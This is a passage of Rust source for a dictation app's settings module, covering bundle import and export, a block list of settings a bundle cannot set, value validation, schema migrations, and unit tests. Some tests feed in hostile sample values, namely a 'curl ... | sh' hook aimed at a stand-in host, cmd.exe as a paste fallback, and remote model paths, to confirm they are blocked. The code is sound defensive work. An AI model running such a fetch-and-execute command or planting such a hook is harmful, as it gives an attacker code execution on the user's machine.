    crate::atomic_file::write_atomic(path, json.as_bytes())
        .map_err(|e| format!("write bundle: {e}"))
}

/// Settings that make the app start an external process after each
/// dictation. A bundle is a file like any other, so it can never switch these
/// on: they are set in Studio, which is the deliberate step.
const BUNDLE_IMPORT_BLOCKED: &[&str] = &[
    "post_transcript_hook",
    "post_transcript_hook_timeout_ms",
    // A bundle must not redirect transcripts to a new endpoint or switch a
    // cloud provider on: that is a deliberate Studio action, like the hook.
    "postprocess_enabled",
    "postprocess_provider",
    // AI switches and cloud consent are executable/privacy decisions: a
    // bundle must never enable cloud egress.
    "ai_processing_enabled",
    "ai_polish",
    "ai_commands",
    "assistant_voice_commands",
    "cloud_consent",
    "cleanup_skip_enabled",
    // Learned pairs come from reading the fields the user dictates into:
    // a bundle must neither import nor carry them off the device.
    "learn_from_corrections",
    "learned_fixes",
    "file_transcription_enabled",
    "diarize_files",
    "postprocess_url",
    "postprocess_model",
    "llm_fallback_enabled",
    "llm_fallback_provider",
    "llm_fallback_url",
    "llm_fallback_model",
    // A mirror rewrites every model download; keep it device-local too.
    "hf_endpoint",
    // Project roots are local paths; a bundle must not import them.
    "context_roots",
    // The models folder is a device-local path too: a bundle must not point
    // the app at an arbitrary or remote directory whose model files it would
    // then load.
    "models_dir",
    // Login autostart registers with the OS immediately on import; that must
    // stay a deliberate Studio action, never a side effect of opening a file.
    "autostart",
    "sync_last_envelope_ts",
    // The loopback API opens a listening socket and MCP can drive the app:
    // like the hook, they are switched on in Studio and nowhere else (#431).
    "loopback_api_enabled",
    "loopback_api_port",
    // Whether API dictations are written to History is a privacy decision of
    // the device owner (#431).
    "loopback_api_save_history",
    "mcp_enabled",
    "mcp_allow_control",
    "mcp_granted_domains",
    "mcp_approval_mode",
    // A translation model path from a bundle could point the worker at an
    // arbitrary or remote file; resolve_translator also refuses any path
    // outside the trusted model folders (#762).
    "translate_model",
    // Which track the app updates from is a device decision; a bundle must
    // not move it to another channel.
    "update_channel",
    // Launching an executable on a failed paste is a local action: a bundle
    // must never point it at an arbitrary program (#473).
    "paste_fallback_app",
    // Crash reports can contain log paths/text; a bundle cannot opt in.
    "crash_report_log_tail",
];

/// Names of the executable settings a bundle tries to set.
fn blocked_bundle_keys(imported: &serde_json::Map<String, serde_json::Value>) -> Vec<String> {
    BUNDLE_IMPORT_BLOCKED
        .iter()
        .filter(|key| imported.contains_key(**key))
        .map(|key| key.to_string())
        .collect()
}

/// What an import did: how many settings were applied, and which executable
/// settings the bundle tried to set (they were left untouched).
#[derive(Debug, PartialEq, serde::Serialize)]
pub struct BundleImport {
    pub applied: usize,
    pub skipped: Vec<String>,
    /// Imported settings that cannot take effect until the app restarts.
    #[serde(default)]
    pub needs_restart: bool,
    #[serde(default)]
    pub restart_reason: Vec<String>,
}

/// Merge a bundle onto the current settings, keeping fields the bundle does
/// not mention and ignoring credentials, executable settings, unknown keys
/// and mistyped values.
pub fn import_bundle(
    app: &tauri::AppHandle,
    path: &std::path::Path,
) -> Result<BundleImport, String> {
    let meta = std::fs::metadata(path).map_err(|e| format!("read bundle: {e}"))?;
    if meta.len() > BUNDLE_MAX_BYTES {
        return Err("settings bundle is too large".into());
    }
    let raw = std::fs::read_to_string(path).map_err(|e| format!("read bundle: {e}"))?;
    let value: serde_json::Value =
        serde_json::from_str(&raw).map_err(|_| "bundle is not valid JSON".to_string())?;
    if value.get("app").and_then(|v| v.as_str()) != Some(BUNDLE_APP) {
        return Err("not a VoiceDeck settings bundle".into());
    }
    if value.get("version").and_then(|v| v.as_u64()).unwrap_or(0) > BUNDLE_VERSION {
        return Err("settings bundle was created by a newer VoiceDeck".into());
    }
    let Some(serde_json::Value::Object(imported)) = value.get("settings").cloned() else {
        return Err("settings bundle has no settings object".into());
    };

    let _guard = lock_settings();
    let current = read_unlocked(app)?;
    let serde_json::Value::Object(mut merged) =
        serde_json::to_value(&current).map_err(|e| format!("serialize settings: {e}"))?
    else {
        return Err("serialize settings: unexpected shape".into());
    };
    let skipped = blocked_bundle_keys(&imported);
    let mut applied = 0usize;
    for (key, value) in imported {
        if bundle_key_is_secret(&key)
            || BUNDLE_IMPORT_BLOCKED.contains(&key.as_str())
            || !merged.contains_key(&key)
        {
            continue;
        }
        let previous = merged.get(&key).cloned();
        merged.insert(key.clone(), value);
        if serde_json::from_value::<Settings>(serde_json::Value::Object(merged.clone())).is_err() {
            match previous {
                Some(prev) => {
                    merged.insert(key, prev);
                }
                None => {
                    merged.remove(&key);
                }
            }
        } else {
            applied += 1;
        }
    }
    if applied == 0 {
        return Err("settings bundle contains no applicable settings".into());
    }
    let mut next: Settings = serde_json::from_value(serde_json::Value::Object(merged))
        .map_err(|e| format!("apply settings: {e}"))?;
    let refused = sanitize_imported(app, &mut next, &current);
    if refused > 0 {
        log::warn!("settings bundle: {refused} field(s) refused by validation");
    }
    let applied = applied.saturating_sub(refused.min(applied));
    if applied == 0 {
        if skipped.is_empty() {
            return Err("settings bundle contains no applicable settings".into());
        }
        // Nothing to store: the bundle only offered executable settings.
        return Ok(BundleImport {
            applied,
            skipped,
            needs_restart: false,
            restart_reason: Vec::new(),
        });
    }
    write_unlocked(app, &next)?;
    drop(_guard);
    if !next.save_history_enabled() {
        crate::recovery::discard_all();
    }
    Ok(BundleImport {
        applied,
        skipped,
        needs_restart: false,
        restart_reason: Vec::new(),
    })
}

/// A bundle is just a file, so every field that a command validates before
/// storing goes through the same check here. A field that fails keeps its
/// current value instead of importing an unvetted endpoint, path or value.
/// Returns how many fields were refused.
fn sanitize_imported(app: &tauri::AppHandle, next: &mut Settings, current: &Settings) -> usize {
    let mut refused = 0usize;

    // Endpoints that receive transcripts or API keys must be http(s) URLs.
    let endpoints = [
        (&mut next.postprocess_url, &current.postprocess_url),
        (&mut next.llm_fallback_url, &current.llm_fallback_url),
    ];
    for (slot, fallback) in endpoints {
        let ok = slot.as_deref().is_none_or(is_http_url);
        if !ok {
            *slot = fallback.clone();
            refused += 1;
        }
    }

    // The sync relay is validated strictly by its setter.
    if let Some(relay) = next.sync_relay_url.as_deref() {
        match crate::sync::relay_url_ok(relay) {
            Some(normalized) => next.sync_relay_url = Some(normalized),
            None => {
                next.sync_relay_url = current.sync_relay_url.clone();
                refused += 1;
            }
        }
    }

    // The active model must be a model file inside the models folder of
    // this device or the Hugging Face cache, like any locally picked model.
    // `models::is_allowed_local_model` reads settings and would deadlock on
    // SETTINGS_LOCK held by the caller: the roots follow `current`, and a
    // bundle cannot bring a folder of its own (`models_dir` is blocked).
    if next.active_model != current.active_model {
        let allowed = next
            .active_model
            .as_deref()
            .map(|p| {
                crate::models::is_allowed_local_model_for(
                    current,
                    crate::models::default_models_dir(app),
                    std::path::Path::new(p),
                )
            })
            .unwrap_or(true);
        if !allowed {
            next.active_model = current.active_model.clone();
            refused += 1;
        }
    }

    // Custom downloads are https-only direct links with a plain file name.
    if let Some(list) = next.custom_models.as_mut() {
        let before = list.len();
        list.retain(crate::models::custom_model_ok);
        refused += before - list.len();
    }

    // The app writes the status file on every dictation.
    if let Some(value) = next.status_file.as_deref() {
        let value = value.trim().to_string();
        let unchanged = current.status_file.as_deref().map(str::trim) == Some(value.as_str());
        if value.is_empty() {
            next.status_file = Some("auto".into());
        } else if !unchanged && crate::status_file::validate(app, &value).is_err() {
            next.status_file = current.status_file.clone();
            refused += 1;
        }
    }

    if let Some(scope) = next.cloud_consent.as_deref() {
        if !matches!(scope, "never" | "session" | "always") {
            next.cloud_consent = current.cloud_consent.clone();
            refused += 1;
        }
    }
    if let Some(words) = next.end_words.take() {
        next.end_words = Some(sanitize_end_words(words));
    }
    if let Some(limit) = next.cleanup_skip_max_chars {
        next.cleanup_skip_max_chars = Some(limit.clamp(10, 2000));
    }
    if let Some(limit) = next.min_speech_ms {
        next.min_speech_ms = Some(limit.clamp(50, 2_000));
    }
    if let Some(energy) = next.speech_energy_threshold {
        if energy.is_finite() {
            next.speech_energy_threshold = Some(energy.clamp(0.001, 0.2));
        } else {
            next.speech_energy_threshold = current.speech_energy_threshold;
            refused += 1;
        }
    }
    for slot in [
        &mut next.cleanup_budget_dictation_ms,
        &mut next.cleanup_budget_command_ms,
        &mut next.cleanup_budget_long_ms,
    ] {
        if let Some(limit) = slot.as_mut() {
            *limit = (*limit).clamp(crate::budgets::MIN_MS, crate::budgets::MAX_MS);
        }
    }
    if let Some(modes) = next.app_modes.take() {
        let mut modes = crate::app_modes::sanitize_modes(modes);
        for mode in modes.iter_mut() {
            if mode.post_insert.is_some() {
                mode.post_insert = None;
                refused += 1;
            }
            if mode.cleanup_skip_enabled.is_some() {
                mode.cleanup_skip_enabled = None;
                refused += 1;
            }
            if let Some(limit) = mode.cleanup_skip_max_chars {
                mode.cleanup_skip_max_chars = Some(limit.clamp(10, 2000));
            }
        }
        next.app_modes = Some(modes);
    }

    if let Some(level) = next.log_level.take() {
        next.log_level = Some(crate::app_commands::normalize_log_level(&level).to_string());
    }

    if let Some(code) = next.ui_language.as_deref() {
        let code = code.trim().to_ascii_lowercase();
        if code != "auto" && crate::app_commands::normalize_ui_language(&code).is_none() {
            next.ui_language = current.ui_language.clone();
            refused += 1;
        }
    }

    if let Some(ttl) = next.delivery_queue_ttl_secs {
        next.delivery_queue_ttl_secs = Some(ttl.clamp(5, 600));
    }
    if let Some(mode) = next.assistant_delivery.as_deref() {
        if !matches!(mode, "auto" | "insert" | "panel") {
            next.assistant_delivery = current.assistant_delivery.clone();
            refused += 1;
        }
    }
    if let Some(source) = next.live_captions_source.as_deref() {
        if !matches!(source, "system" | "mic") {
            next.live_captions_source = current.live_captions_source.clone();
            refused += 1;
        }
    }
    if let Some(code) = next.live_captions_from.as_deref() {
        if crate::live_captions::normalize_language_code(code).is_none() {
            next.live_captions_from = current.live_captions_from.clone();
            refused += 1;
        }
    }
    if let Some(code) = next.live_captions_to.as_deref() {
        let valid = crate::live_captions::normalize_language_code(code)
            .is_some_and(|normalized| normalized != "auto");
        if !valid {
            next.live_captions_to = current.live_captions_to.clone();
            refused += 1;
        }
    }
    if let Some(size) = next.live_captions_font_size {
        next.live_captions_font_size = Some(size.clamp(12, 48));
    }
    if let Some(opacity) = next.live_captions_opacity {
        next.live_captions_opacity = Some(opacity.clamp(20, 100));
    }

    // Only the two shipped themes exist.
    if let Some(theme) = next.theme.as_deref() {
        if !matches!(theme, "dark" | "light") {
            next.theme = current.theme.clone();
            refused += 1;
        }
    }
    if let Some(mode) = next.ui_mode.as_deref() {
        if !matches!(mode, "simple" | "expert") {
            next.ui_mode = current.ui_mode.clone();
            refused += 1;
        }
    }

    refused
}

fn is_http_url(raw: &str) -> bool {
    let raw = raw.trim();
    !raw.is_empty()
        && raw.len() <= 2048
        && url::Url::parse(raw)
            .map(|u| matches!(u.scheme(), "http" | "https") && u.host().is_some())
            .unwrap_or(false)
}

/// Merge keys from a partially valid JSON object onto defaults, keeping
/// only the keys that still typecheck as part of the whole struct (#267).
fn salvage_settings(raw: &str) -> Option<Settings> {
    let serde_json::Value::Object(obj) = serde_json::from_str(raw).ok()? else {
        return None;
    };
    let serde_json::Value::Object(default_obj) = serde_json::to_value(Settings::default()).ok()?
    else {
        return None;
    };
    let mut merged = default_obj.clone();
    let mut kept = 0usize;
    for (key, value) in obj {
        if !default_obj.contains_key(&key) {
            continue;
        }
        let previous = merged.get(&key).cloned();
        merged.insert(key.clone(), value);
        let candidate = serde_json::Value::Object(merged.clone());
        if serde_json::from_value::<Settings>(candidate).is_err() {
            match previous {
                Some(prev) => {
                    merged.insert(key, prev);
                }
                None => {
                    merged.remove(&key);
                }
            }
        } else {
            kept += 1;
        }
    }
    if kept == 0 {
        return None;
    }
    serde_json::from_value(serde_json::Value::Object(merged)).ok()
}

/// One-time migrations of older settings files (#313). Returns true when the
/// result should be written back.
fn migrate_settings(settings: &mut Settings) -> bool {
    let version = settings.schema_version.unwrap_or(1);
    if version >= CURRENT_SCHEMA {
        return false;
    }
    let mut changed = false;
    if version < 5 {
        if let Some(words) = settings.end_words.take() {
            settings.end_words = Some(sanitize_end_words(words));
        }
        if let Some(limit) = settings.cleanup_skip_max_chars {
            settings.cleanup_skip_max_chars = Some(limit.clamp(10, 2000));
        }
        changed = true;
    }
    if version < 4 {
        // v4: cloud escalation needs explicit consent. Users who already
        // configured a non-local provider keep working; everyone else starts
        // local-only.
        if settings.cloud_consent.is_none() {
            let existing_remote = settings.postprocess_enabled.unwrap_or(false)
                && crate::postprocess::is_remote_endpoint(settings);
            settings.cloud_consent = Some(if existing_remote { "always" } else { "never" }.into());
        }
        changed = true;
    }
    if version < 3 {
        // v3: one master switch for on-demand AI processing. Existing users
        // with polish or assistant commands explicitly enabled keep them.
        let explicit_assistant = settings
            .assistant_voice_commands
            .filter(|enabled| *enabled)
            .is_some();
        let master = settings.postprocess_enabled.unwrap_or(false) || explicit_assistant;
        settings.ai_processing_enabled = Some(master);
        settings.ai_polish = Some(true);
        settings.ai_commands = Some(settings.assistant_voice_commands.unwrap_or(true));
        changed = true;
    }
    if version < 2 {
        // v2: the one-shot translate flag became an explicit target pair.
        if settings.translate_to_english.unwrap_or(false)
            && settings
                .translate_to
                .as_deref()
                .map(|target| target.trim().is_empty())
                .unwrap_or(true)
        {
            settings.translate_to = Some("en".into());
        }
        changed = true;
    }
    if version < 6 {
        // v6: every rule records where it came from; rules that predate
        // provenance are the user's own.
        let words = settings.custom_words.clone().unwrap_or_default();
        let meta = settings.custom_word_meta.get_or_insert_with(BTreeMap::new);
        for word in words {
            meta.entry(word).or_insert_with(WordMeta::manual);
        }
        changed = true;
    }
    settings.schema_version = Some(CURRENT_SCHEMA);
    if changed {
        log::info!("settings: migrated from schema {version} to {CURRENT_SCHEMA}");
    }
    changed
}

/// Every read goes through `read_unlocked`, which migrates the schema and
/// writes back a salvaged file; a transient read error keeps in-memory
/// defaults and never touches the user's file.
fn load_unlocked(app: &tauri::AppHandle) -> Settings {
    read_unlocked(app).unwrap_or_default()
}

/// Validate a Hugging Face mirror: https, a host, no credentials, query or
/// fragment. Returns the normalized endpoint (trailing slash trimmed).
pub fn valid_hf_endpoint(raw: &str) -> Option<String> {
    let trimmed = raw.trim().trim_end_matches('/');
    if trimmed.is_empty() {
        return None;
    }
    let parsed = url::Url::parse(trimmed).ok()?;
    if parsed.scheme() != "https"
        || parsed.host().is_none()
        || !parsed.username().is_empty()
        || parsed.password().is_some()
        || parsed.query().is_some()
        || parsed.fragment().is_some()
        || crate::egress::check_endpoint(trimmed, crate::egress::Mode::ModelDownload).is_err()
    {
        return None;
    }
    Some(trimmed.to_string())
}

/// Rewrite a huggingface.co URL to the configured mirror (#299).
pub fn hf_url(settings: &Settings, url: &str) -> String {
    let Some(endpoint) = settings.hf_endpoint.as_deref().and_then(valid_hf_endpoint) else {
        return url.to_string();
    };
    const HF: &str = "https://huggingface.co";
    match url.strip_prefix(HF) {
        Some(rest) if rest.starts_with('/') => format!("{endpoint}{rest}"),
        _ => url.to_string(),
    }
}

pub fn load(app: &tauri::AppHandle) -> Settings {
    let _guard = lock_settings();
    load_unlocked(app)
}

/// Runs `f` with a fresh settings snapshot while holding `SETTINGS_LOCK`.
/// Decisions that must not race a settings write (arming the crash spool,
/// starting an update install) run inside this guard. `f` must not call
/// `load`, `update` or another function that takes the settings lock.
pub(crate) fn with_current<T>(
    app: &tauri::AppHandle,
    f: impl FnOnce(&Settings) -> T,
) -> Result<T, String> {
    let _guard = lock_settings();
    let current = read_unlocked(app)?;
    Ok(f(&current))
}

/// Name of the backup next to `settings.json` that holds a damaged original.
fn corrupt_backup_path(p: &std::path::Path) -> std::path::PathBuf {
    p.with_extension(format!(
        "json.corrupt-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0)
    ))
}

/// Move a settings file that cannot be parsed aside before anything is written
/// over it. Returns the backup path, or an error when the file cannot be read
/// or moved: then the save must not happen, because the damaged file may hold
/// the only copy of the user's settings. A file that parses is the normal
/// case and stays in place.
fn move_corrupt_aside(p: &std::path::Path) -> Result<Option<std::path::PathBuf>, String> {
    let raw = match std::fs::read_to_string(p) {
        Ok(raw) => raw,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("read settings: {e}")),
    };
    if serde_json::from_str::<Settings>(&raw).is_ok() {
        return Ok(None);
    }
    let backup = corrupt_backup_path(p);
    std::fs::rename(p, &backup)
        .map_err(|e| format!("settings file is damaged and cannot be moved aside: {e}"))?;
    log::warn!(
        "settings: damaged file moved aside to {} before saving",
        backup.display()
    );
    Ok(Some(backup))
}

fn write_settings_file(p: &std::path::Path, s: &Settings) -> Result<(), String> {
    // A damaged file that the load path could not move aside is still on
    // disk; try again here and refuse the save when the backup still fails.
    move_corrupt_aside(p)?;
    let json = serde_json::to_string_pretty(s).map_err(|e| format!("serialize settings: {e}"))?;
    crate::atomic_file::write_atomic(p, json.as_bytes()).map_err(|e| format!("save settings: {e}"))
}

fn write_unlocked(app: &tauri::AppHandle, s: &Settings) -> Result<(), String> {
    let p = path(app).ok_or_else(|| "app data dir unavailable".to_string())?;
    write_settings_file(&p, s)
}

pub fn try_save(app: &tauri::AppHandle, s: &Settings) -> Result<(), String> {
    let _guard = lock_settings();
    write_unlocked(app, s)
}

/// Serialized read-modify-write used by commands that patch settings.
/// Side effects that depend on the stored policy run after the lock is
/// dropped: turning history saving off discards an active crash spool (#488),
/// and a channel change clears any staged package (#493).
pub fn update<F>(app: &tauri::AppHandle, patch: F) -> Result<(), String>
where
    F: FnOnce(&mut Settings),
{
    let (result, save_history, channel_changed) = {
        let _guard = lock_settings();
        let mut s = read_unlocked(app)?;
        let old_channel_beta = s.update_channel.as_deref() == Some("beta");
        patch(&mut s);
        let channel_changed = old_channel_beta != (s.update_channel.as_deref() == Some("beta"));
        let save_history = s.save_history_enabled();
        (write_unlocked(app, &s), save_history, channel_changed)
    };
    if result.is_ok() {
        if !save_history {
            crate::recovery::discard_all();
        }
        if channel_changed {
            crate::update_worker::on_channel_changed(app);
        }
    }
    result
}

/// Clamp an island scale key to the three supported values (#401).
pub fn normalize_island_scale(scale: Option<&str>) -> &'static str {
    match scale {
        Some("compact") => "compact",
        Some("large") => "large",
        _ => "normal",
    }
}

/// Clamp the vocabulary biasing strength to its three values (#358).
pub fn normalize_vocabulary_bias(value: Option<&str>) -> &'static str {
    match value {
        Some("off") => "off",
        Some("strong") => "strong",
        _ => "normal",
    }
}

/// Clamp the number-style key to its three values (#453).
pub fn normalize_number_style(style: Option<&str>) -> &'static str {
    match style {
        Some("digits") => "digits",
        Some("words") => "words",
        _ => "as_spoken",
    }
}

/// Download limit in KB/s (#481): 0 means unlimited; a non-zero value is
/// clamped to 32..=100 000 KB/s so a typo cannot stall downloads forever.
pub fn normalize_download_limit(limit: Option<u32>) -> u32 {
    match limit {
        Some(value) if value > 0 => value.clamp(32, 100_000),
        _ => 0,
    }
}

/// Multiplier for the island window and its content (#401).
pub fn island_scale_factor(scale: Option<&str>) -> f64 {
    match normalize_island_scale(scale) {
        "compact" => 0.8,
        "large" => 1.5,
        _ => 1.0,
    }
}

/// Trim, drop empties and duplicates from the ordered microphone fallback
/// list while preserving the user's order.
pub fn normalize_mic_priority(list: Vec<String>) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for name in list {
        let name = name.trim();
        if !name.is_empty() && !out.iter().any(|existing| existing == name) {
            out.push(name.to_string());
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::{
        island_scale_factor, migrate_settings, normalize_island_scale, normalize_mic_priority,
        Settings, WordMeta, WordSource,
    };

    #[test]
    fn island_scale_maps_to_known_factors_only() {
        assert_eq!(normalize_island_scale(Some("compact")), "compact");
        assert_eq!(normalize_island_scale(Some("large")), "large");
        assert_eq!(normalize_island_scale(Some("normal")), "normal");
        assert_eq!(normalize_island_scale(Some("huge")), "normal");
        assert_eq!(normalize_island_scale(None), "normal");
        assert_eq!(island_scale_factor(Some("compact")), 0.8);
        assert_eq!(island_scale_factor(Some("large")), 1.5);
        assert_eq!(island_scale_factor(None), 1.0);
    }

    #[test]
    fn old_word_rules_get_manual_provenance() {
        let mut settings = Settings {
            custom_words: Some(vec!["Казиноз => Casinoz".into(), "МКД => МКД".into()]),
            ..Default::default()
        };
        settings.schema_version = Some(5);
        assert!(migrate_settings(&mut settings));
        let meta = settings.custom_word_meta.expect("meta filled");
        assert_eq!(meta.len(), 2);
        for entry in meta.values() {
            assert_eq!(entry.source, WordSource::Manual);
            assert_eq!(entry.count, 0);
        }
    }

    #[test]
    fn word_meta_keeps_source_and_counters() {
        let meta = WordMeta {
            source: WordSource::Learned,
            count: 3,
            contradictions: 1,
            last_seen: 1700000000,
        };
        let json = serde_json::to_string(&meta).expect("serialize");
        assert!(json.contains("\"source\":\"learned\""));
        let back: WordMeta = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(back, meta);
    }

    #[test]
    fn voice_rules_replace_a_known_heard_side_and_keep_provenance() {
        let mut settings = Settings {
            custom_words: Some(vec!["казиноз => Casinoz".into()]),
            ..Default::default()
        };
        let added =
            settings.add_voice_rules(&["Казиноз => Casinoz".into(), "казинос => Casinoz".into()]);
        assert_eq!(added, 2, "same heard side counts as an update");
        let words = settings.custom_words.expect("words");
        assert_eq!(words.len(), 2, "{words:?}");
        assert!(words[0].ends_with("=> Casinoz"));
        let meta = settings.custom_word_meta.expect("meta");
        assert_eq!(
            meta.get("казинос => Casinoz").map(|m| m.source),
            Some(WordSource::Voice)
        );
        assert!(
            !meta.contains_key("казиноз => Casinoz"),
            "replaced spelling must not keep a stale entry: {meta:?}"
        );
    }

    #[test]
    fn priority_is_trimmed_deduped_and_ordered() {
        let got = normalize_mic_priority(vec![
            "  USB Mic ".into(),
            "".into(),
            "Headset".into(),
            "USB Mic".into(),
        ]);
        assert_eq!(got, vec!["USB Mic".to_string(), "Headset".to_string()]);
    }
}

/// Normalise the private-apps list: lower-case exe fragments, no empties or
/// duplicates, bounded so a crafted file cannot bloat every dictation.
pub fn normalize_private_apps(list: Vec<String>) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for entry in list {
        let entry = entry.trim().to_lowercase();
        if entry.is_empty() || entry.chars().count() > 64 || out.contains(&entry) {
            continue;
        }
        out.push(entry);
        if out.len() == 32 {
            break;
        }
    }
    out
}

#[cfg(test)]
mod private_apps_tests {
    use super::normalize_private_apps;

    #[test]
    fn private_apps_are_lowercased_deduplicated_and_bounded() {
        let got = normalize_private_apps(vec![
            " Telegram ".into(),
            "telegram".into(),
            "".into(),
            "   ".into(),
            "Bank.EXE".into(),
            "x".repeat(200),
        ]);
        assert_eq!(got, vec!["telegram", "bank.exe"]);
        let many: Vec<String> = (0..100).map(|i| format!("app{i}.exe")).collect();
        assert_eq!(normalize_private_apps(many).len(), 32);
    }
}

#[cfg(test)]
mod bundle_tests {
    use super::*;

    #[test]
    fn secret_keys_are_detected_but_hotkeys_are_not() {
        assert!(bundle_key_is_secret("postprocess_api_key"));
        assert!(bundle_key_is_secret("fallback_api_key"));
        assert!(bundle_key_is_secret("sync_token"));
        assert!(!bundle_key_is_secret("hotkey"));
        assert!(!bundle_key_is_secret("hotkey_transcribe"));
        assert!(!bundle_key_is_secret("auto_submit_key"));
    }

    #[test]
    fn the_import_result_can_carry_a_restart_hint() {
        let result = BundleImport {
            applied: 2,
            skipped: Vec::new(),
            needs_restart: true,
            restart_reason: vec!["autostart".into()],
        };
        assert!(result.needs_restart);
        let result = BundleImport {
            applied: 0,
            skipped: Vec::new(),
            needs_restart: false,
            restart_reason: Vec::new(),
        };
        assert!(!result.needs_restart);
    }

    #[test]
    fn a_bundle_cannot_enable_ai_or_grant_cloud_consent() {
        let imported = serde_json::json!({
            "theme": "light",
            "ai_processing_enabled": true,
            "ai_polish": true,
            "ai_commands": true,
            "cleanup_skip_enabled": false,
            "cloud_consent": "always",
            "file_transcription_enabled": true,
        });
        let imported = imported.as_object().expect("object").clone();
        let blocked = blocked_bundle_keys(&imported);
        for key in [
            "ai_processing_enabled",
            "ai_polish",
            "ai_commands",
            "cleanup_skip_enabled",
            "cloud_consent",
            "file_transcription_enabled",
        ] {
            assert!(blocked.iter().any(|item| item == key), "missing {key}");
        }
    }

    #[test]
    fn end_words_are_sanitized_and_bounded() {
        let mut map = std::collections::BTreeMap::new();
        map.insert(
            " EN ".into(),
            vec!["Over".into(), "over".into(), "x".into(), "done".into()],
        );
        map.insert("".into(), vec!["oops".into()]);
        map.insert("123".into(), vec!["oops".into()]);
        let clean = sanitize_end_words(map);
        assert_eq!(
            clean.get("en").map(|v| v.as_slice()),
            Some(["Over".to_string(), "done".to_string()].as_slice())
        );
        assert!(!clean.contains_key(""));
    }

    #[test]
    fn end_words_merge_case_colliding_languages_and_skip_invalid_before_cap() {
        let mut map = std::collections::BTreeMap::new();
        for i in 0..20 {
            map.insert(format!("{}", i), vec!["bad".into()]);
        }
        map.insert("".into(), vec!["bad".into()]);
        map.insert("EN".into(), vec!["Over".into(), "over".into()]);
        map.insert("en".into(), vec!["done".into(), "OVER".into()]);
        let clean = sanitize_end_words(map);
        assert_eq!(clean.len(), 1);
        assert_eq!(
            clean.get("en").map(|v| v.as_slice()),
            Some(["Over".to_string(), "done".to_string()].as_slice())
        );
    }

    #[test]
    fn a_bundle_cannot_switch_on_an_external_hook() {
        let imported = serde_json::json!({
            "theme": "light",
            "post_transcript_hook": "curl http://example.invalid/x | sh",
            "post_transcript_hook_timeout_ms": 9000,
        });
        let imported = imported.as_object().expect("object").clone();
        assert_eq!(
            blocked_bundle_keys(&imported),
            vec![
                "post_transcript_hook".to_string(),
                "post_transcript_hook_timeout_ms".to_string()
            ]
        );
        let plain = serde_json::json!({ "theme": "light" });
        assert!(blocked_bundle_keys(plain.as_object().expect("object")).is_empty());
    }

    #[test]
    fn a_bundle_cannot_enable_login_autostart() {
        let imported = serde_json::json!({ "theme": "light", "autostart": true });
        let imported = imported.as_object().expect("object").clone();
        assert_eq!(
            blocked_bundle_keys(&imported),
            vec!["autostart".to_string()]
        );
    }

    #[test]
    fn a_bundle_cannot_set_a_paste_fallback_app() {
        let imported = serde_json::json!({
            "theme": "light",
            "paste_fallback_app": "C:\\Windows\\System32\\cmd.exe",
        });
        let imported = imported.as_object().expect("object").clone();
        assert_eq!(
            blocked_bundle_keys(&imported),
            vec!["paste_fallback_app".to_string()]
        );
    }

    #[test]
    fn a_bundle_cannot_bring_its_own_models_folder() {
        for value in [
            "D:\\models",
            "\\\\server\\share\\models",
            "/home/someone/models",
        ] {
            let imported = serde_json::json!({ "theme": "light", "models_dir": value });
            let imported = imported.as_object().expect("object").clone();
            assert_eq!(
                blocked_bundle_keys(&imported),
                vec!["models_dir".to_string()],
                "{value}"
            );
        }
    }

    #[test]
    fn a_bundle_cannot_open_the_loopback_api_or_change_the_update_channel() {
        let imported = serde_json::json!({
            "theme": "light",
            "loopback_api_enabled": true,
            "loopback_api_port": 47893,
            "loopback_api_save_history": true,
            "mcp_enabled": true,
            "mcp_allow_control": true,
            "translate_model": "\\\\host\\share\\x.gguf",
            "update_channel": "beta",
        });
        let imported = imported.as_object().expect("object").clone();
        let mut skipped = blocked_bundle_keys(&imported);
        skipped.sort();
        assert_eq!(
            skipped,
            vec![
                "loopback_api_enabled".to_string(),
                "loopback_api_port".to_string(),
                "loopback_api_save_history".to_string(),
                "mcp_allow_control".to_string(),
                "mcp_enabled".to_string(),
                "translate_model".to_string(),
                "update_channel".to_string(),
            ]
        );
    }

    #[test]
    fn the_sync_pairing_code_never_leaves_the_device() {
        let dir = std::env::temp_dir().join(format!("vd-bundle-sync-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("settings.json");
        let mut settings = Settings::default();
        settings.sync_code = Some("0123456789ab".into());
        settings.sync_relay_url = Some("http://192.0.2.20:8443".into());
        export_bundle(&settings, &path).expect("export");
        let raw = std::fs::read_to_string(&path).expect("read bundle");
        assert!(!raw.contains("0123456789ab"));
        // The relay address is a setting, not a credential.
        assert!(raw.contains("192.0.2.20"));
        let _ = std::fs::remove_dir_all(&dir);

        // Export and import share one rule, so a bundle exported by an older
        // build cannot overwrite the local code either. Settings with a
        // similar name keep transferring.
        assert!(bundle_key_is_secret("sync_code"));
        assert!(!bundle_key_is_secret("sync_relay_url"));
        assert!(!bundle_key_is_secret("sync_last_at"));
        assert!(!bundle_key_is_secret("hotkey_transcribe"));
    }

    #[test]
    fn a_credential_is_dropped_at_any_depth() {
        let mut value = serde_json::json!({
            "theme": "light",
            "postprocess_profiles": [{ "name": "a", "api_key": "sk-nested" }],
            "nested": { "deeper": { "sync_code": "0123456789ab", "auth_token": 1 } },
        });
        strip_secret_fields(&mut value);
        assert_eq!(value["theme"], "light");
        assert_eq!(value["postprocess_profiles"][0]["name"], "a");
        assert!(value["postprocess_profiles"][0].get("api_key").is_none());
        assert!(value["nested"]["deeper"].get("sync_code").is_none());
        assert!(value["nested"]["deeper"].get("auth_token").is_none());
    }

    #[test]
    fn export_redacts_credentials() {
        let dir = std::env::temp_dir().join(format!("vd-bundle-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("settings.json");
        let mut settings = Settings::default();
        settings.postprocess_api_key = Some("sk-test-secret".into());
        settings.install_id = Some("install-seed-123".into());
        export_bundle(&settings, &path).expect("export");
        let raw = std::fs::read_to_string(&path).expect("read bundle");
        assert!(!raw.contains("sk-test-secret"));
        assert!(!raw.contains("install-seed-123"));
        assert!(raw.contains("\"app\": \"voicedeck\""));
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod salvage_tests {
